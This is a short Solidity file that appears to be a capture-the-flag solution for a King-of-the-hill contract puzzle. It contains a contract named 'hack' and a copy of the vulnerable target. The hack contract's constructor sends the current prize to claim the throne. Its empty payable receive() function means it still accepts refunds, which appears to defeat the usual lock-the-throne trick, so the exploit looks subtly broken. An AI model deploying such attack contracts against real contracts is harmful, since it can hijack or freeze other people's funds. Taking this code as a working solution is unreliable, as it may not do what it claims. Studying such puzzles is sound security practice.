// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
contract hack {
    constructor (address payable target ) payable {
        uint256 prize = King(target).prize();
        (bool ok,) = target.call{value: prize}("");
        require (ok, "call failed");
    }
    receive() external payable { 
    }
}
contract King {
    address king;
    uint256 public prize;
    address public owner;

    constructor() payable {
        owner = msg.sender;
        king = msg.sender;
        prize = msg.value;
    }

    receive() external payable {
        require(msg.value >= prize || msg.sender == owner);
        payable(king).transfer(msg.value);
        king = msg.sender;
        prize = msg.value;
    }

    function _king() public view returns (address) {
        return king;
    }
}